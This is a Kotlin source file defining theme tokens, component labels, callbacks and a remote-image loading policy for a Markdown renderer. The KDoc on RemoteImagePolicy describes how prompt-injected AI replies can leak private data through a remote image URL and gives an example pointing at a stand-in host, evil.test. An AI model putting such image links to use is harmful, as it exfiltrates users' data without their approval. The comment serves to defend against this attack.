package crow.markdown

import crow.signals.Context
import crow.signals.contextOf
import crow.style.Style
import crow.ui.Dp
import crow.ui.FontWeight
import crow.ui.TextStyle
import crow.ui.Unspecified
import crow.ui.dp

/**
 * Themeable visual tokens for unstyled [Markdown] and [StreamingMarkdown] rendering.
 *
 * Design systems (or bespoke apps) provide a custom [MarkdownStyle] via [LocalMarkdownStyle] or
 * directly as a parameter without needing any core workarounds.
 */
public data class MarkdownStyle(
    /** Base paragraph and list item typography. */
    public val bodyStyle: TextStyle = TextStyle(fontSizeSp = 15f, lineHeightSp = 22f),
    /** Heading typography for levels 1..6 (index 0 = H1, index 5 = H6). */
    public val headingStyles: List<TextStyle> = defaultHeadingStyles(Unspecified),
    /** Monospace typography used for fenced and indented code blocks. */
    public val codeStyle: TextStyle =
        TextStyle(fontSizeSp = 13f, lineHeightSp = 19f, monospace = true),
    /** Typography for blockquote text. */
    public val quoteStyle: TextStyle = TextStyle(fontSizeSp = 15f, lineHeightSp = 22f),
    /** Typography for table header cells. */
    public val tableHeaderStyle: TextStyle =
        TextStyle(fontSizeSp = 13.5f, fontWeight = FontWeight.SemiBold, lineHeightSp = 19f),
    /** Typography for table body cells. */
    public val tableCellStyle: TextStyle = TextStyle(fontSizeSp = 13.5f, lineHeightSp = 19f),
    /** Typography for footnotes, image captions, and small UI labels. */
    public val captionStyle: TextStyle = TextStyle(fontSizeSp = 12f, lineHeightSp = 16f),
    /** Typography for display math expressions. */
    public val mathStyle: TextStyle = TextStyle(fontSizeSp = 16f, lineHeightSp = 22f),
    /** Primary text color (ARGB, or [Unspecified] to inherit [crow.ui.LocalContentColor]). */
    public val textColor: Int = 0xFF1F2328.toInt(),
    /** Secondary/muted text color for captions, line numbers, and metadata. */
    public val mutedTextColor: Int = 0xFF656D76.toInt(),
    /** Link foreground color. */
    public val linkColor: Int = 0xFF0969DA.toInt(),
    /** Inline code span background pill color. */
    public val inlineCodeBackground: Int = 0x1F818B98,
    /** Inline code span foreground color ([Unspecified] inherits [textColor]). */
    public val inlineCodeColor: Int = Unspecified,
    /** Fenced/indented code block body background color. */
    public val codeBackground: Int = 0xFFF6F8FA.toInt(),
    /** Code block header strip background color. */
    public val codeHeaderBackground: Int = 0xFFEAEEF2.toInt(),
    /** Code block outer border color. */
    public val codeBorderColor: Int = 0xFFD0D7DE.toInt(),
    /** Blockquote vertical accent bar color. */
    public val quoteBarColor: Int = 0xFFD0D7DE.toInt(),
    /** Optional blockquote container background tint (`0` for transparent). */
    public val quoteBackground: Int = 0x00000000,
    /** Thematic break and hairline separator color. */
    public val dividerColor: Int = 0xFFD0D7DE.toInt(),
    /** Table header row background color. */
    public val tableHeaderBackground: Int = 0xFFF6F8FA.toInt(),
    /** Alternating table row background color (`0` for no striping). */
    public val tableStripeBackground: Int = 0x08000000,
    /** Table cell & outer border color. */
    public val tableBorderColor: Int = 0xFFD0D7DE.toInt(),
    /** Citation chip background color. */
    public val citationBackground: Int = 0x220969DA,
    /** Citation chip text color. */
    public val citationTextColor: Int = 0xFF0969DA.toInt(),
    /** Collapsible `<details>` container background color. */
    public val detailsBackground: Int = 0xFFF6F8FA.toInt(),
    /** Collapsible `<details>` border color. */
    public val detailsBorderColor: Int = 0xFFD0D7DE.toInt(),
    /** Display math block background color. */
    public val mathBackground: Int = 0xFFF6F8FA.toInt(),
    /** Mermaid diagram canvas surface color. */
    public val mermaidBackground: Int = 0xFFFAFAFA.toInt(),
    /** Mermaid node fill color. */
    public val mermaidNodeFill: Int = 0xFFEFF6FF.toInt(),
    /** Mermaid node outline stroke color. */
    public val mermaidNodeBorder: Int = 0xFF2563EB.toInt(),
    /** Mermaid edge/arrow stroke color. */
    public val mermaidEdgeColor: Int = 0xFF475569.toInt(),
    /** Mermaid diagram label text color. */
    public val mermaidTextColor: Int = 0xFF0F172A.toInt(),
    /** Color palette cycled for Mermaid pie chart slices. */
    public val mermaidPiePalette: List<Int> = DefaultPiePalette,
    /** Syntax highlighting color palette for code blocks. */
    public val syntaxColors: SyntaxColors = SyntaxColors.Light,
    /** Vertical spacing between adjacent top-level blocks. */
    public val blockSpacing: Dp = 10.dp,
    /** Extra top spacing applied above headings. */
    public val headingTopSpacing: Dp = 6.dp,
    /** Horizontal indentation per nested list level. */
    public val listIndent: Dp = 18.dp,
    /** Width of the blockquote vertical bar. */
    public val quoteBarWidth: Dp = 3.dp,
    /** Corner radius for code blocks, tables, details, math, and Mermaid cards. */
    public val cornerRadius: Dp = 8.dp,
    /** Maximum vertical height for tall table bodies before internal vertical scrolling pins the header (`Dp.Unspecified` disables capping). */
    public val maxTableBodyHeight: Dp = 320.dp,
    /** Row count threshold above which [maxTableBodyHeight] activates pinned-header vertical scrolling. */
    public val tablePinnedHeaderRowThreshold: Int = 8,
) {
    /** Returns the [TextStyle] for heading [level] (`1..6`). */
    public fun headingStyle(level: Int): TextStyle {
        val idx = (level - 1).coerceIn(0, headingStyles.lastIndex)
        return headingStyles[idx]
    }

    public companion object {
        private val DefaultPiePalette: List<Int> =
            listOf(
                0xFF2563EB.toInt(),
                0xFF16A34A.toInt(),
                0xFFEA580C.toInt(),
                0xFF9333EA.toInt(),
                0xFF0891B2.toInt(),
                0xFFDC2626.toInt(),
                0xFFCA8A04.toInt(),
                0xFFDB2777.toInt(),
            )

        private fun defaultHeadingStyles(color: Int): List<TextStyle> =
            listOf(
                TextStyle(fontSizeSp = 24f, color = color, fontWeight = FontWeight.Bold, lineHeightSp = 31f),
                TextStyle(fontSizeSp = 20f, color = color, fontWeight = FontWeight.Bold, lineHeightSp = 27f),
                TextStyle(fontSizeSp = 17.5f, color = color, fontWeight = FontWeight.SemiBold, lineHeightSp = 24f),
                TextStyle(fontSizeSp = 15.5f, color = color, fontWeight = FontWeight.SemiBold, lineHeightSp = 22f),
                TextStyle(fontSizeSp = 14.5f, color = color, fontWeight = FontWeight.SemiBold, lineHeightSp = 20f),
                TextStyle(fontSizeSp = 13.5f, color = color, fontWeight = FontWeight.Medium, lineHeightSp = 19f),
            )

        /** Unstyled light default theme. */
        public val Default: MarkdownStyle = MarkdownStyle()

        /** Unstyled dark default theme. */
        public val Dark: MarkdownStyle =
            MarkdownStyle(
                textColor = 0xFFE6EDF3.toInt(),
                mutedTextColor = 0xFF8B949E.toInt(),
                linkColor = 0xFF58A6FF.toInt(),
                inlineCodeBackground = 0x336E7681,
                codeBackground = 0xFF161B22.toInt(),
                codeHeaderBackground = 0xFF21262D.toInt(),
                codeBorderColor = 0xFF30363D.toInt(),
                quoteBarColor = 0xFF3B434B.toInt(),
                dividerColor = 0xFF30363D.toInt(),
                tableHeaderBackground = 0xFF161B22.toInt(),
                tableStripeBackground = 0x14FFFFFF,
                tableBorderColor = 0xFF30363D.toInt(),
                citationBackground = 0x3358A6FF,
                citationTextColor = 0xFF79C0FF.toInt(),
                detailsBackground = 0xFF161B22.toInt(),
                detailsBorderColor = 0xFF30363D.toInt(),
                mathBackground = 0xFF161B22.toInt(),
                mermaidBackground = 0xFF0D1117.toInt(),
                mermaidNodeFill = 0xFF1E293B.toInt(),
                mermaidNodeBorder = 0xFF60A5FA.toInt(),
                mermaidEdgeColor = 0xFF94A3B8.toInt(),
                mermaidTextColor = 0xFFF1F5F9.toInt(),
                syntaxColors = SyntaxColors.Dark,
            )
    }
}

/**
 * Controls when [Markdown] and [StreamingMarkdown] load images from non-local URLs.
 *
 * Markdown images whose URLs point to a remote host (such as `https://` or `http://`) trigger an
 * outbound request as soon as the block renders. In untrusted or model-written text (for example
 * AI assistant replies exposed to prompt injection), an attacker can embed private data in an
 * image URL (`![](https://evil.test/?q=...)`) to exfiltrate it without any tool call or approval.
 *
 * Use [OnTap] whenever rendering untrusted or model-generated Markdown so remote images render as
 * a tap-to-load button naming the host and only load after the person taps. Local device schemes
 * (`file`, `content`, and `android.resource`) continue to load directly. Use [Load] (the default)
 * for trusted first-party documents.
 */
public enum class RemoteImagePolicy {
    /** Load all images immediately when rendered (the default). */
    Load,

    /**
     * Render remote images (any URL outside the local `file`, `content`, and `android.resource`
     * schemes) as a tap-to-load placeholder naming the host; load only after the person taps.
     */
    OnTap,
}

/**
 * Behavioral & chrome configuration for [Markdown] and [StreamingMarkdown] components.
 *
 * Separate from [MarkdownStyle] so design systems can customize labels, toggles, formatters, and
 * `crow.style.Style` recipes for interactive buttons and containers without touching core logic.
 */
public data class MarkdownComponents(
    /** Whether code blocks display a line-number gutter by default. */
    public val showLineNumbers: Boolean = false,
    /** Whether code blocks soft-wrap lines by default (`false` = horizontal scroll). */
    public val defaultWrapCode: Boolean = false,
    /** Shows the Copy button in code block headers. */
    public val showCodeCopyButton: Boolean = true,
    /** Shows the Wrap/Scroll toggle button in code block headers. */
    public val showCodeWrapToggle: Boolean = true,
    /** Shows the Expand button on tables when [MarkdownCallbacks.onTableExpand] is provided. */
    public val showTableExpandButton: Boolean = true,
    /** Shows the Diagram/Source toggle button in Mermaid block headers. */
    public val showMermaidSourceToggle: Boolean = true,
    /** Label for the code block copy action. */
    public val copyLabel: String = "Copy",
    /** Temporary feedback label shown after copying a code block. */
    public val copiedLabel: String = "Copied",
    /** Duration in milliseconds that [copiedLabel] remains shown (`0` disables auto-reset). */
    public val copiedFeedbackDurationMs: Long = 2000L,
    /** Label shown on the wrap toggle when horizontal scrolling is active. */
    public val wrapLabel: String = "Wrap",
    /** Label shown on the wrap toggle when soft wrapping is active. */
    public val scrollLabel: String = "Scroll",
    /** Label for the table full-screen expand action. */
    public val expandTableLabel: String = "Expand",
    /** Label for switching a Mermaid block to Diagram view. */
    public val diagramLabel: String = "Diagram",
    /** Label for switching a Mermaid block to Source view. */
    public val sourceLabel: String = "Source",
    /** Bullet glyphs cycled across nested unordered list depths. */
    public val bulletMarkers: List<String> = listOf("•", "◦", "▪"),
    /** Optional `crow.style.Style` applied to interactive action buttons (Copy, Wrap, Expand). */
    public val actionButtonStyle: Style = Style.None,
    /** Optional `crow.style.Style` applied to collapsible `<details>` trigger rows. */
    public val detailsTriggerStyle: Style = Style.None,
    /** Formats a fenced code block's raw language tag for display in the header bar. */
    public val formatLanguageLabel: (String?) -> String = { lang ->
        val resolved = CodeLanguage.fromInfoString(lang)
        if (resolved != CodeLanguage.Plain) resolved.displayName
        else lang?.trim()?.takeIf { it.isNotEmpty() } ?: "Text"
    },
    /** Formats an inline [MarkdownInline.Citation] badge string. */
    public val formatCitationLabel: (MarkdownInline.Citation) -> String = { cite ->
        "[${cite.displayLabel}]"
    },
    /**
     * Controls whether remote images load immediately ([RemoteImagePolicy.Load]) or require a tap
     * ([RemoteImagePolicy.OnTap]) to prevent URL-based data exfiltration in untrusted text.
     */
    public val remoteImages: RemoteImagePolicy = RemoteImagePolicy.Load,
) {
    public companion object {
        /** Default unstyled component behaviors and labels. */
        public val Default: MarkdownComponents = MarkdownComponents()
    }
}

/**
 * Interactive callbacks for [Markdown] and [StreamingMarkdown].
 *
 * All callbacks are optional; omitted handlers fall back to sensible built-in behavior (e.g.
 * code copy writes to Android's system clipboard even when [onCodeCopy] is `null`).
 */
public data class MarkdownCallbacks(
    /** Invoked when the user taps any inline link, reference link, or autolink. */
    public val onLinkClick: ((url: String) -> Unit)? = null,
    /** Invoked when the user taps a citation or footnote reference badge (`[1]`, `[^cite]`). */
    public val onCitationClick: ((citation: MarkdownInline.Citation) -> Unit)? = null,
    /** Invoked after the user taps Copy on a code block (in addition to writing the clipboard). */
    public val onCodeCopy: ((code: String, language: String?) -> Unit)? = null,
    /** Invoked when the user taps an inline image. */
    public val onImageClick: ((image: MarkdownInline.Image) -> Unit)? = null,
    /** Invoked when the user taps the Expand action on a GFM table (for full-screen sheet/dialog). */
    public val onTableExpand: ((table: MarkdownBlock.Table) -> Unit)? = null,
) {
    public companion object {
        /** No-op callback bundle. */
        public val Empty: MarkdownCallbacks = MarkdownCallbacks()
    }
}

/** Ambient [MarkdownStyle] provided to descendant [Markdown] and [StreamingMarkdown] components. */
public val LocalMarkdownStyle: Context<MarkdownStyle> = contextOf(MarkdownStyle.Default)

/** Ambient [MarkdownComponents] provided to descendant [Markdown] and [StreamingMarkdown] components. */
public val LocalMarkdownComponents: Context<MarkdownComponents> = contextOf(MarkdownComponents.Default)
